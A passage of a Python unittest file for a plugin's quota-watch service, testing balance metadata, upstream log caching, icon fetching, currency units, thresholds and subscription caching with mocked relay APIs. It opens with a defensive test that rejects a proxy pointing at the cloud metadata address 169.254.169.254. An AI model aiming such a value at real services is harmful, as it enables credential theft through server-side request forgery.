                    "http_proxy": "http://169.254.169.254:8080",
                }
                self.assertEqual(svc._resolve_global_http_proxy(), "")

                await svc.close()

        asyncio.run(run())

    def test_balance_metadata_upstream_logs_cache_and_pricing_resolver_bridge(self):
        async def run():
            with tempfile.TemporaryDirectory() as tmp:
                log_fetches = [0]

                def router(method, url, _kw):
                    if url.endswith("/api/status"):
                        return _FakeResponse(
                            200,
                            {
                                "success": True,
                                "data": {
                                    "system_name": "星渊",
                                    "server_address": "https://api.syuan.org",
                                    "quota_display_type": "CNY",
                                    "quota_per_unit": 500000,
                                    "usd_exchange_rate": 1,
                                    "price": 1,
                                },
                            },
                        )
                    if url.endswith("/api/user/self"):
                        return _FakeResponse(
                            200,
                            {"success": True, "data": {"id": 12, "username": "xy", "quota": 31805000, "used_quota": 5000000, "group": "vip"}},
                        )
                    if url.endswith("/api/subscription/self"):
                        return _FakeResponse(404, b"")
                    if "/api/log/self?p=1&page_size=1&type=2" in url:
                        return _FakeResponse(200, {"success": True, "data": {"items": []}})
                    if "/api/log/self?p=1&page_size=40&type=2" in url:
                        log_fetches[0] += 1
                        return _FakeResponse(
                            200,
                            {
                                "success": True,
                                "data": {
                                    "items": [
                                        {
                                            "created_at": 1795470000,
                                            "model_name": "gemini-4-hydrogen",
                                            "token_name": "companion-bot",
                                            "group": "vip",
                                            "prompt_tokens": 10000,
                                            "completion_tokens": 500,
                                            "quota": 500000,
                                            "other": json.dumps({"billing_source": "subscription", "cache_tokens": 6000, "group_ratio": 0.65}),
                                        },
                                        {
                                            "created_at": 1795460000,
                                            "model_name": "claude-sonnet",
                                            "token_name": "cli-dev",
                                            "group": "default",
                                            "prompt_tokens": 2000,
                                            "completion_tokens": 400,
                                            "quota": 1000000,
                                            "other": json.dumps({"billing_source": "wallet", "cache_tokens": 0, "group_ratio": 1.0}),
                                        },
                                    ]
                                },
                            },
                        )
                    return _FakeResponse(404, b"")

                ctrl = _make_controller(tmp)
                svc = get_quota_watch_service(ctrl, Path(tmp), session_factory=_mock_factory(router)[0])
                _, _, tok = svc.store.read()
                _, _, _, tok = svc.store.upsert_station(
                    tok,
                    {
                        "id": "syuan",
                        "name": "星渊",
                        "adapter_id": "newapi_user_id",
                        "base_url": "https://aiapi.syuan.org",
                        "auth_token": "tok-syuan-secret",
                        "user_id": "12",
                        "participate_in_awareness": True,
                    },
                )
                svc.store.update_awareness(tok, {"mode": "primary", "primary_station_id": "syuan"})
                await svc.refresh_station("syuan")

                # 1) MultiStationBalancePort.balance_metadata works on both success & error paths
                port = configured_balance_port(ctrl.config, context=ctrl.context, runtime_root=Path(tmp), controller=ctrl)
                obs = await port.fetch()
                meta = port.balance_metadata(obs)
                self.assertEqual(meta["source_kind"], "quota_dashboard")
                self.assertEqual(meta["awareness_mode"], "primary")
                self.assertEqual(meta["station_id"], "syuan")
                self.assertEqual(meta["station_name"], "星渊")
                self.assertTrue(meta["is_primary_explicit"])
                self.assertEqual(meta["participating_count"], 1)
                self.assertEqual(meta["currency_symbol"], "¥")

                # Even without observation (error path), station_name stays populated
                meta_err = port.balance_metadata(None)
                self.assertEqual(meta_err["station_name"], "星渊")
                self.assertEqual(meta_err["source_kind"], "quota_dashboard")

                # 2) GET /quota/upstream-logs: wallet vs subscription, cache hit rate, 5-min cache on token_name filter
                api = ModelWebAPI(ctrl)

                async def fake_auth(allow_query_keys=()):
                    return (ctrl.session, NS(), NS(), None)

                with patch.object(api, "_run_authorized_read", side_effect=fake_auth):
                    with patch("astrbot_host.quota_api.request", _FakeRequest(query={"station_id": "syuan", "days": "7"})):
                        res_all = await api._quota_api.upstream_logs()
                    self.assertEqual(res_all["status"], "ok")
                    d_all = res_all["data"]
                    self.assertFalse(d_all["counted_in_private_companion_budget"])
                    self.assertEqual(d_all["total_calls"], 2)
                    self.assertEqual(d_all["subscription_calls"], 1)
                    self.assertEqual(d_all["wallet_calls"], 1)
                    self.assertAlmostEqual(d_all["subscription_cost"], 1.0, places=4)
                    self.assertAlmostEqual(d_all["wallet_cost"], 2.0, places=4)
                    self.assertAlmostEqual(d_all["cache_hit_rate"], 50.0, places=1)
                    self.assertEqual(d_all["token_names"], ["cli-dev", "companion-bot"])
                    self.assertAlmostEqual(d_all["observed_groups"]["vip"], 0.65, places=4)
                    self.assertEqual(log_fetches[0], 1)

                    # Filtered by token_name hits cache (0 new fetches) while keeping full token_names list
                    with patch("astrbot_host.quota_api.request", _FakeRequest(query={"station_id": "syuan", "days": "7", "token_name": "companion-bot"})):
                        res_filt = await api._quota_api.upstream_logs()
                    self.assertEqual(res_filt["status"], "ok")
                    self.assertEqual(log_fetches[0], 1)
                    self.assertTrue(res_filt["data"]["cached"])
                    self.assertEqual(res_filt["data"]["total_calls"], 1)
                    self.assertEqual(res_filt["data"]["token_names"], ["cli-dev", "companion-bot"])

                # 3) resolve_station_for_origin matches alias api.syuan.org <-> aiapi.syuan.org + exposes observed_group_ratios
                resolved = svc.resolve_station_for_origin("https://api.syuan.org/v1")
                self.assertIsNotNone(resolved)
                self.assertEqual(resolved["station_id"], "syuan")
                self.assertEqual(resolved["auth_token"], "tok-syuan-secret")
                self.assertEqual(resolved["user_id"], "12")
                self.assertEqual(resolved["group_name"], "vip")
                self.assertAlmostEqual(resolved["observed_group_ratios"]["vip"], 0.65, places=4)
                self.assertIsNone(svc.resolve_station_for_origin("https://unrelated.example.test"))

                # 3b) Overseas Stripe CUSTOM + default RMB price=7.3 must NOT leak 7.3 as USD fiat_per_base_unit
                def stripe_router(method, url, _kw):
                    if url.endswith("/api/status"):
                        return _FakeResponse(
                            200,
                            {
                                "success": True,
                                "data": {
                                    "system_name": "Global Stripe Relay",
                                    "server_address": "https://stripe.example.test",
                                    "quota_display_type": "CUSTOM",
                                    "quota_per_unit": 500000,
                                    "custom_currency_symbol": "★",
                                    "custom_currency_exchange_rate": 10,
                                    "usd_exchange_rate": 7.3,
                                    "price": 7.3,
                                },
                            },
                        )
                    if url.endswith("/api/user/self"):
                        return _FakeResponse(200, {"success": True, "data": {"id": 99, "quota": 5_000_000, "used_quota": 0, "group": "pro"}})
                    if url.endswith("/api/user/topup/info"):
                        return _FakeResponse(
                            200,
                            {"success": True, "data": {"price": 7.3, "enable_stripe_topup": True, "pay_methods": [{"type": "stripe"}]}},
                        )
                    if "/api/log/self" in url:
                        return _FakeResponse(200, {"success": True, "data": {"items": []}})
                    return _FakeResponse(404, b"")

                svc._session_factory = _mock_factory(stripe_router)[0]
                _, _, tok_stripe = svc.store.read()
                svc.store.upsert_station(
                    tok_stripe,
                    {
                        "id": "stripe-usd",
                        "name": "Global Stripe Relay",
                        "adapter_id": "newapi",
                        "base_url": "https://stripe.example.test",
                        "auth_token": "tok-stripe",
                    },
                )
                await svc.refresh_station("stripe-usd")
                resolved_stripe = svc.resolve_station_for_origin("https://stripe.example.test/v1")
                self.assertIsNotNone(resolved_stripe)
                self.assertEqual(resolved_stripe["fiat_currency"], "USD")
                self.assertIsNone(resolved_stripe["fiat_per_base_unit"])

                # 4) PricingCatalogService injection works safely both standalone & with setter
                cat_svc = api._pricing_catalog_service(Path(tmp), ctrl.session)
                self.assertIsNotNone(cat_svc)

                await close_quota_watch_services(ctrl)

        asyncio.run(run())

    def test_icon_cold_start_disk_hit_single_flight_lazy_fetch_and_bg_refresh_flag(self):
        async def run():
            with tempfile.TemporaryDirectory() as tmp:
                icon_hits = [0]

                def router(method, url, _kw):
                    if url.endswith("/api/status"):
                        return _FakeResponse(
                            200,
                            {
                                "success": True,
                                "data": {
                                    "system_name": "冷启动站",
                                    "server_address": "https://alias-cold.example.test",
                                    "quota_display_type": "CNY",
                                    "quota_per_unit": 500000,
                                    "logo": "/logo.png",
                                },
                            },
                        )
                    if url.endswith("/logo.png"):
                        icon_hits[0] += 1
                        return _FakeResponse(200, PNG_BYTES, {"Content-Type": "image/png"})
                    if url.endswith("/api/user/self"):
                        return _FakeResponse(200, {"success": True, "data": {"quota": 5_000_000, "used_quota": 0}})
                    if "/api/log/self" in url:
                        return _FakeResponse(200, {"success": True, "data": {"items": []}})
                    return _FakeResponse(404, b"")

                ctrl = _make_controller(tmp)
                svc1 = get_quota_watch_service(ctrl, Path(tmp), session_factory=_mock_factory(router)[0])
                _, _, tok = svc1.store.read()
                svc1.store.upsert_station(
                    tok,
                    {
                        "id": "cold-st",
                        "name": "冷启动站",
                        "adapter_id": "newapi",
                        "base_url": "https://cold.example.test",
                        "auth_token": "tok-cold",
                    },
                )
                # 1) Initial dashboard before any snapshot reports background_refresh_scheduled=True
                api = ModelWebAPI(ctrl)

                async def fake_auth(allow_query_keys=()):
                    return (ctrl.session, NS(), NS(), None)

                with patch.object(api, "_run_authorized_read", side_effect=fake_auth):
                    with patch("astrbot_host.quota_api.request", _FakeRequest()):
                        res_dash = await api._quota_api.dashboard()
                    self.assertEqual(res_dash["status"], "ok")
                    self.assertTrue(res_dash["data"]["background_refresh_scheduled"])

                await close_quota_watch_services(ctrl)

                # 2) Clear disk logos to test cold-start miss -> Single-Flight lazy fetch on GET /quota/icon
                logo_dir = Path(tmp) / "quota" / "logos"
                if logo_dir.exists():
                    for p in logo_dir.iterdir():
                        p.unlink(missing_ok=True)
                icon_hits[0] = 0

                svc2 = get_quota_watch_service(ctrl, Path(tmp), session_factory=_mock_factory(router)[0])
                with patch.object(api, "_run_authorized_read", side_effect=fake_auth):
                    with patch("astrbot_host.quota_api.request", _FakeRequest(query={"id": "cold-st"})):
                        r1, r2 = await asyncio.gather(api._quota_api.icon(), api._quota_api.icon())
                self.assertEqual(r1["status"], "ok")
                self.assertTrue(r1["data"]["available"])
                self.assertEqual(r1["data"]["data_url"], r2["data"]["data_url"])
                self.assertEqual(icon_hits[0], 1, "Concurrent /quota/icon misses must collapse via single-flight")
                self.assertTrue((logo_dir / "cold-st.bin").exists())
                await close_quota_watch_services(ctrl)

                # 3) Cold restart with empty memory: GET /quota/icon serves directly from disk (0 upstream fetches!)
                icon_hits[0] = 0
                svc3 = get_quota_watch_service(ctrl, Path(tmp), session_factory=_mock_factory(router)[0])
                # Seed a snapshot with ok=True and empty logo_version to verify dashboard backfills disk logo_version
                from companion_v2.model_gateway.quota import QuotaSnapshot

                svc3.snapshot_cache.put(
                    QuotaSnapshot(
                        station_id="cold-st",
                        ok=True,
                        remaining=10.0,
                        display_type="CNY",
                        logo_version="",
                        checked_at="2026-11-24T12:00:00+00:00",
                    )
                )
                dash_backfill = svc3.get_dashboard_payload(runtime=ctrl.runtime, session=ctrl.session)
                self.assertTrue(
                    dash_backfill["snapshots"]["cold-st"]["logo_version"],
                    "get_dashboard_payload must backfill logo_version from persistent disk cache when snapshot logo_version is empty",
                )
                with patch.object(api, "_run_authorized_read", side_effect=fake_auth):
                    with patch("astrbot_host.quota_api.request", _FakeRequest(query={"id": "cold-st"})):
                        r_disk = await api._quota_api.icon()
                self.assertEqual(r_disk["status"], "ok")
                self.assertTrue(r_disk["data"]["available"])
                self.assertTrue(r_disk["data"]["data_url"].startswith("data:image/png;base64,"))
                self.assertEqual(icon_hits[0], 0, "Restarted service should hit persistent disk logo cache without network I/O")

                await close_quota_watch_services(ctrl)

        asyncio.run(run())

    def test_display_unit_endpoint_and_balance_currency_context_for_all_modes(self):
        async def run():
            with tempfile.TemporaryDirectory() as tmp:
                pstore = PricingSettingsStore(Path(tmp))
                pdoc = pstore.read()
                pstore.update(pdoc["revision"], {"display_currency": "CNY", "exchange_rate": {"mode": "manual", "manual_usd_cny": 6.68}})

                upstream_hits = [0]

                def router(method, url, _kw):
                    upstream_hits[0] += 1
                    if url.endswith("/api/status"):
                        return _FakeResponse(
                            200,
                            {
                                "success": True,
                                "data": {
                                    "system_name": "Credit Relay",
                                    "quota_display_type": "CUSTOM",
                                    "quota_per_unit": 500000,
                                    "custom_currency_symbol": "🍪",
                                    "custom_currency_exchange_rate": 10,
                                    "price": 1,
                                },
                            },
                        )
                    if url.endswith("/api/user/self"):
                        return _FakeResponse(200, {"success": True, "data": {"id": 1, "quota": 36649136, "used_quota": 500000}})
                    if url.endswith("/api/user/topup/info"):
                        return _FakeResponse(200, {"success": True, "data": {"price": 1, "pay_methods": [{"type": "alipay"}]}})
                    if url.endswith("/api/subscription/self"):
                        return _FakeResponse(404, b"")
                    if "/api/log/self" in url:
                        return _FakeResponse(200, {"success": True, "data": {"items": []}})
                    return _FakeResponse(404, b"")

                ctrl = _make_controller(tmp)
                svc = get_quota_watch_service(ctrl, Path(tmp), session_factory=_mock_factory(router)[0])
                _, _, tok = svc.store.read()
                _, _, _, tok = svc.store.upsert_station(
                    tok,
                    {
                        "id": "relay-credit",
                        "name": "Credit Relay",
                        "adapter_id": "newapi",
                        "base_url": "https://credit-relay.example.test",
                        "auth_token": "secret-credit-relay-tok",
                        "participate_in_awareness": True,
                    },
                )
                svc.store.update_awareness(tok, {"mode": "primary", "primary_station_id": "relay-credit"})
                await svc.refresh_station("relay-credit")

                api = ModelWebAPI(ctrl)
                route_paths = {path for path, _h, _m, _d in api.routes()}
                self.assertIn("/astrbot_plugin_private_companion/model/quota/stations/<station_id>/display-unit", route_paths)

                async def fake_auth(allow_query_keys=()):
                    return (ctrl.session, NS(), NS(), None)

                with patch.object(api, "_run_authorized_read", side_effect=fake_auth):
                    # 1) GET /model/balance returns legacy fields + structured 3-way currency_context
                    res_bal = await api.balance()
                    self.assertEqual(res_bal["status"], "ok")
                    bal = res_bal["data"]
                    self.assertTrue(bal["available"])
                    self.assertEqual(bal["station_id"], "relay-credit")
                    cc = bal["currency_context"]
                    self.assertEqual(cc["scope_key"], "station:relay-credit")
                    self.assertEqual(cc["available_units"], ["native", "cny", "usd"])
                    self.assertEqual(cc["preferred_unit"], "native")
                    self.assertAlmostEqual(cc["usd_cny_rate"], 6.68, places=2)
                    self.assertAlmostEqual(cc["cny_amount"], 73.298272, places=3)
                    self.assertAlmostEqual(cc["usd_amount"], 73.298272 / 6.68, places=3)
                    self.assertEqual(cc["rate_caption"], "10 🍪 = ¥1")

                    # 2) POST /quota/stations/<station_id>/display-unit persists without touching secrets or upstream!
                    hits_before = upstream_hits[0]
                    req_unit = _FakeRequest(body={"display_unit_mode": "usd"})
                    with patch("astrbot_host.quota_api.request", req_unit):
                        res_u = await api._quota_api.save_station_display_unit(station_id="relay-credit")
                    self.assertEqual(res_u["status"], "ok")
                    self.assertEqual(res_u["data"]["display_unit_mode"], "usd")
                    self.assertEqual(upstream_hits[0], hits_before, "Display unit update must not hit upstream")
                    stored, _, _ = svc.store.read()
                    self.assertEqual(stored[0].display_unit_mode, "usd")
                    self.assertEqual(stored[0].auth_token, "secret-credit-relay-tok")

                    # Reject unknown extra fields & invalid mode
                    with patch("astrbot_host.quota_api.request", _FakeRequest(body={"display_unit_mode": "cny", "auth_token": "hack"})):
                        res_bad = await api._quota_api.save_station_display_unit(station_id="relay-credit")
                    self.assertEqual(res_bad["status"], "error")
                    self.assertEqual(res_bad["data"]["code"], "quota_request_invalid")

                    # Re-reading /model/balance reflects persisted preferred_unit='usd'
                    res_bal2 = await api.balance()
                    self.assertEqual(res_bal2["data"]["currency_context"]["preferred_unit"], "usd")

                await close_quota_watch_services(ctrl)

        asyncio.run(run())

    def test_wallet_balance_port_omits_fake_total_and_thresholds_endpoint_updates_atomically(self):
        from companion_v2.proactive.balance_events import balance_level

        async def run():
            with tempfile.TemporaryDirectory() as tmp:
                probe_hits = [0]

                def router(method, url, _kw):
                    if url.endswith("/api/status"):
                        return _FakeResponse(
                            200,
                            {"success": True, "data": {"system_name": "星渊", "quota_display_type": "CNY", "quota_per_unit": 500000, "usd_exchange_rate": 1}},
                        )
                    if url.endswith("/api/user/self"):
                        probe_hits[0] += 1
                        # Remaining ¥55.73, lifetime spent ¥807.48 (6.46% if miscalculated!)
                        return _FakeResponse(
                            200,
                            {"success": True, "data": {"quota": 27_865_000, "used_quota": 403_740_000, "group": "default"}},
                        )
                    if url.endswith("/api/subscription/self"):
                        return _FakeResponse(404, b"")
                    if "/api/log/self" in url:
                        return _FakeResponse(200, {"success": True, "data": {"items": []}})
                    return _FakeResponse(404, b"")

                ctrl = _make_controller(tmp)
                svc = get_quota_watch_service(ctrl, Path(tmp), session_factory=_mock_factory(router)[0])
                _, _, tok = svc.store.read()
                _, _, _, tok = svc.store.upsert_station(
                    tok,
                    {
                        "id": "syuan",
                        "name": "星渊",
                        "adapter_id": "newapi",
                        "base_url": "https://api.syuan.org",
                        "auth_token": "secret-syuan-tok",
                        "participate_in_awareness": True,
                    },
                )
                svc.store.update_awareness(tok, {"mode": "primary", "primary_station_id": "syuan"})
                await svc.refresh_station("syuan")
                self.assertEqual(probe_hits[0], 1)

                # MultiStationBalancePort MUST pass total=None for wallet so balance_level never fires false % alert!
                port = configured_balance_port(ctrl.config, context=ctrl.context, runtime_root=Path(tmp), controller=ctrl)
                obs = await port.fetch()
                self.assertAlmostEqual(float(obs.balance), 55.73, places=2)
                self.assertIsNone(obs.total)
                default_prefs = {
                    "balance_low_threshold": Decimal("10"),
                    "balance_critical_threshold": Decimal("3"),
                    "balance_low_percent_threshold": Decimal("15"),
                    "balance_critical_percent_threshold": Decimal("5"),
                }
                self.assertIsNone(balance_level(obs, default_prefs))

                # POST /quota/stations/<station_id>/thresholds updates thresholds atomically with 0 upstream re-probes
                api = ModelWebAPI(ctrl)

                async def fake_auth(allow_query_keys=()):
                    return (ctrl.session, NS(), NS(), None)

                with patch.object(api, "_run_authorized_read", side_effect=fake_auth):
                    # Raise low_threshold to 60 -> ¥55.73 immediately becomes "low"
                    with patch(
                        "astrbot_host.quota_api.request",
                        _FakeRequest(body={"low_threshold": 60, "critical_threshold": 20}),
                    ):
                        res_low = await api._quota_api.save_station_thresholds(station_id="syuan")
                    self.assertEqual(res_low["status"], "ok")
                    self.assertEqual(probe_hits[0], 1, "Threshold update must not re-probe upstream")
                    self.assertEqual(res_low["data"]["summary"]["health_by_id"]["syuan"], "low")
                    self.assertEqual(res_low["data"]["summary"]["effective_thresholds_by_id"]["syuan"]["low"], 60.0)
                    self.assertEqual(res_low["data"]["summary"]["effective_thresholds_by_id"]["syuan"]["source"], "custom")

                    # Set low_threshold=0 -> alerts disabled, back to "normal", auth_token intact
                    with patch(
                        "astrbot_host.quota_api.request",
                        _FakeRequest(body={"low_threshold": 0}),
                    ):
                        res_off = await api._quota_api.save_station_thresholds(station_id="syuan")
                    self.assertEqual(res_off["status"], "ok")
                    self.assertEqual(res_off["data"]["summary"]["health_by_id"]["syuan"], "normal")
                    self.assertEqual(res_off["data"]["summary"]["effective_thresholds_by_id"]["syuan"]["source"], "disabled")

                    # Verify secret preserved cleanly
                    stored, _, _ = svc.store.read()
                    self.assertEqual(stored[0].auth_token, "secret-syuan-tok")

                await close_quota_watch_services(ctrl)

        asyncio.run(run())

    def test_transient_subscription_failure_preserves_cached_subscriptions_while_confirmed_empty_clears(self):
        from datetime import timedelta

        async def run():
            with tempfile.TemporaryDirectory() as tmp:
                now_box = [datetime(2026, 11, 29, 12, 0, tzinfo=timezone.utc)]
                mode = ["ok_with_plan"]
                balance_raw = [25_000_000]  # 500 🍪 / ¥50

                def router(method, url, _kw):
                    now_ts = int(now_box[0].timestamp())
                    if url.endswith("/api/status"):
                        return _FakeResponse(
                            200,
                            {
                                "success": True,
                                "data": {
                                    "system_name": "Resilient Relay",
                                    "server_address": "https://resilient.example.test",
                                    "quota_display_type": "CUSTOM",
                                    "quota_per_unit": 500000,
                                    "custom_currency_symbol": "🍪",
                                    "custom_currency_exchange_rate": 10,
                                    "price": 1,
                                },
                            },
                        )
                    if url.endswith("/api/user/self"):
                        return _FakeResponse(
                            200,
                            {"success": True, "data": {"id": 7, "quota": balance_raw[0], "used_quota": 5_000_000}},
                        )
                    if url.endswith("/api/user/topup/info"):
                        return _FakeResponse(200, {"success": True, "data": {"price": 1, "pay_methods": [{"type": "alipay"}]}})
                    if "/api/log/self" in url:
                        return _FakeResponse(200, {"success": True, "data": {"items": []}})
                    if url.endswith("/api/subscription/self"):
                        if mode[0] == "ok_with_plan":
                            return _FakeResponse(
                                200,
                                {
                                    "success": True,
                                    "data": {
                                        "subscriptions": [
                                            {
                                                "plan": {"title": "Pro"},
                                                "subscription": {
                                                    "status": "active",
                                                    "amount_total": 50_000_000,
                                                    "amount_used": 10_000_000,
                                                    "end_time": now_ts + 86400 * 20,
                                                    "quota_limits": [
                                                        {
                                                            "period_seconds": 604800,
                                                            "amount_total": 15_000_000,
                                                            "amount_used": 5_000_000,
                                                            "last_reset_time": now_ts - 86400,
                                                        }
                                                    ],
                                                },
                                            }
                                        ]
                                    },
                                },
                            )
                        if mode[0] == "timeout":
                            raise asyncio.TimeoutError()
                        if mode[0] == "http_503":
                            return _FakeResponse(503, b"service temporarily unavailable")
                        if mode[0] == "confirmed_empty":
                            return _FakeResponse(200, {"success": True, "data": {"subscriptions": []}})
                    return _FakeResponse(404, b"")

                ctrl = _make_controller(tmp)
                ctrl.now = lambda: now_box[0]
                svc = get_quota_watch_service(
                    ctrl,
                    Path(tmp),
                    session_factory=_mock_factory(router)[0],
                )
                svc.manual_cooldown_seconds = 0.0
                _, _, tok = svc.store.read()
                svc.store.upsert_station(
                    tok,
                    {
                        "id": "resilient-st",
                        "name": "Resilient Relay",
                        "adapter_id": "newapi",
                        "base_url": "https://resilient.example.test",
                        "auth_token": "tok-resilient",
                        "participate_in_awareness": True,
                    },
                )

                # 1) Initial healthy refresh caches Pro subscription with 7-day rolling window
                snap1 = await svc.refresh_station("resilient-st")
                self.assertTrue(snap1.ok)
                self.assertAlmostEqual(snap1.remaining, 500.0, places=2)
                self.assertFalse(snap1.subscriptions_stale)
                self.assertEqual(snap1.subscriptions_error, "")
                self.assertEqual(len(snap1.subscriptions), 1)
                self.assertEqual(snap1.subscriptions[0]["name"], "Pro")
                self.assertEqual(snap1.subscriptions[0]["windows"][0]["label"], "每7天额度")

                # 2) Slow refresh: /api/user/self updates balance to 480 🍪, /api/subscription/self times out ->
                #    cached Pro subscription + rolling window MUST be preserved (never wiped to [])!
                balance_raw[0] = 24_000_000
                mode[0] = "timeout"
                snap2 = await svc.refresh_station("resilient-st")
                self.assertTrue(snap2.ok)
                self.assertAlmostEqual(snap2.remaining, 480.0, places=2)
                self.assertTrue(snap2.subscriptions_stale)
                self.assertIn("超时", snap2.subscriptions_error)
                self.assertIn("已沿用上次缓存", snap2.subscriptions_error)
                self.assertEqual(len(snap2.subscriptions), 1)
                self.assertEqual(snap2.subscriptions[0]["name"], "Pro")
                self.assertEqual(snap2.subscriptions[0]["windows"][0]["label"], "每7天额度")

                # 3) refresh_all with HTTP 503 on /api/subscription/self ALSO preserves cached subscriptions
                balance_raw[0] = 23_000_000
                mode[0] = "http_503"
                snaps_all = await svc.refresh_all(force=True)
                snap3 = snaps_all["resilient-st"]
                self.assertTrue(snap3.ok)
                self.assertAlmostEqual(snap3.remaining, 460.0, places=2)
                self.assertTrue(snap3.subscriptions_stale)
                self.assertIn("503", snap3.subscriptions_error)
                self.assertIn("已沿用上次缓存", snap3.subscriptions_error)
                self.assertEqual(len(snap3.subscriptions), 1)
                self.assertEqual(snap3.subscriptions[0]["name"], "Pro")

                # 4) refresh_for_awareness on stale snapshot with timeout ALSO preserves cached subscriptions
                now_box[0] = now_box[0] + timedelta(minutes=10)
                mode[0] = "timeout"
                specs, _, _, _ = svc._effective_stations()
                aw_snaps = await svc.refresh_for_awareness(specs)
                snap_aw = aw_snaps["resilient-st"]
                self.assertTrue(snap_aw.subscriptions_stale)
                self.assertEqual(len(snap_aw.subscriptions), 1)
                self.assertEqual(snap_aw.subscriptions[0]["name"], "Pro")

                # 5) Confirmed HTTP 200 empty [] clears cached subscriptions & resets stale flags!
                mode[0] = "confirmed_empty"
                snap_cleared = await svc.refresh_station("resilient-st")
                self.assertTrue(snap_cleared.ok)
                self.assertEqual(snap_cleared.subscriptions, ())
                self.assertFalse(snap_cleared.subscriptions_stale)
                self.assertEqual(snap_cleared.subscriptions_error, "")

                # 6) Cross-origin safety guard: never carry cached subscriptions across different server_address origins
                from companion_v2.model_gateway.quota import QuotaSnapshot

                foreign_prev = QuotaSnapshot(
                    station_id="resilient-st",
                    ok=True,
                    remaining=10.0,
                    server_address="https://old-host.example.test",
                    subscriptions=snap1.subscriptions,
                )
                transient_new = QuotaSnapshot(
                    station_id="resilient-st",
                    ok=True,
                    remaining=20.0,
                    server_address="https://new-host.example.test",
                    subscriptions=(),
                    subscriptions_stale=True,
                    subscriptions_error="订阅接口请求超时",
                )
                merged_cross = svc._merge_transient_subscriptions(transient_new, foreign_prev)
                self.assertEqual(merged_cross.subscriptions, ())
                self.assertTrue(merged_cross.subscriptions_stale)

                await close_quota_watch_services(ctrl)

        asyncio.run(run())


if __name__ == "__main__":
    unittest.main()
